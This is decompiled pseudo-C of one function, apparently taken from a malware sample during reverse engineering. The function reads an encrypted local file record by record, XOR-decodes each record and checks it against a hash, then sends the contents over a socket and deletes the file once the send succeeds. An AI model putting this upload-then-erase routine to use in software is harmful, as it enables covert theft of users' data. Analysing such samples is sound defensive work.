FILE *sub_71FBE0()
{
  FILE *result; // eax
  FILE *v1; // edi
  int v2; // esi
  int flag; // eax
  int i; // ebp
  char *v5; // ebx
  int v6; // eax
  signed int v7; // ecx
  char *v8; // eax
  signed int v9; // esi
  char v10; // dl
  int v11; // edx
  signed int j; // eax
  int v13; // esi
  signed int v14; // esi
  char *v15; // eax
  char v16; // dl
  char *v17; // edx
  size_t v18; // ebp
  char *v19; // edx
  char Mode[4]; // [esp+4h] [ebp-14h] BYREF
  size_t ElementCount; // [esp+8h] [ebp-10h] BYREF
  FILE *v22; // [esp+Ch] [ebp-Ch]
  char *buf; // [esp+10h] [ebp-8h]
  int Buffer; // [esp+14h] [ebp-4h] BYREF

  strcpy(Mode, "rb");
  result = fopen(FileName: &byte_80E51C, Mode);
  v1 = result;
  v22 = result;
  if ( result != nullptr )
  {
    fseek(Stream: result, Offset: 0, Origin: 2);
    v2 = ftell(Stream: v1);
    fseek(Stream: v1, Offset: 0, Origin: 0);
    buf = (char *)malloc(Size: v2 + 2);
    *buf = 0;
    flag = v1->_flag;
    for ( i = 0; (flag & 0x10) == 0; v1 = v22 )
    {
      if ( (flag & 0x20) != 0 )
        break;
      if ( sub_76E7C4(&Buffer, ElementSize: 4u, ElementCount: 1u, Stream: v1) == 0 )
        break;
      if ( sub_76E7C4(Buffer: &ElementCount, ElementSize: 4u, ElementCount: 1u, Stream: v1) == 0 )
        break;
      ElementCount ^= 0x70F33A5Fu;
      v5 = (char *)malloc(Size: ElementCount + 1);
      v6 = sub_76E7C4(Buffer: v5, ElementSize: 1u, ElementCount, Stream: v1);
      if ( v6 != ElementCount )
        break;
      v5[ElementCount] = 0;
      v7 = ElementCount;
      v8 = &byte_80E4FC;
      v9 = 0;
      off_80E538 = &byte_80E4FC;
      if ( (int)ElementCount > 0 )
      {
        do
        {
          v5[v9] ^= *v8;
          v10 = *++v8;
          if ( v10 == 0 )
            v8 = &byte_80E4FC;
          ++v9;
        }
        while ( v9 < v7 );
        v7 = ElementCount;
      }
      v11 = 0;
      for ( j = 0; j < v7; v11 = v13 )
        v13 = v5[j++] - 1664117991 * v11;
      if ( Buffer != v11 )
      {
        free(Block: v5);
        break;
      }
      v14 = 0;
      off_80E538 = &byte_80E4EC;
      v15 = &byte_80E4EC;
      if ( v7 > 0 )
      {
        do
        {
          v16 = *v15++ ^ v5[v14];
          v5[v14] = v16;
          if ( *v15 == 0 )
            v15 = &byte_80E4EC;
          ++v14;
        }
        while ( v14 < v7 );
        v7 = ElementCount;
      }
      v17 = buf;
      qmemcpy(&buf[i], v5, v7);
      v18 = ElementCount + i;
      v19 = &v17[v18];
      *(_DWORD *)v19 = dword_80E52C;
      *((_WORD *)v19 + 2) = word_80E530;
      v19[6] = byte_80E532;
      i = v18 + 7;
      free(Block: v5);
      flag = v22->_flag;
    }
    fclose(Stream: v1);
    ElementCount = send(s: fd, buf, len: i, flags: 0);
    if ( (int)ElementCount > 0 )
    {
      return (FILE *)remove(FileName: &byte_80E51C);
    }
    else
    {
      result = (FILE *)closesocket(s: fd);
      fd = -1;
    }
  }
  return result;
}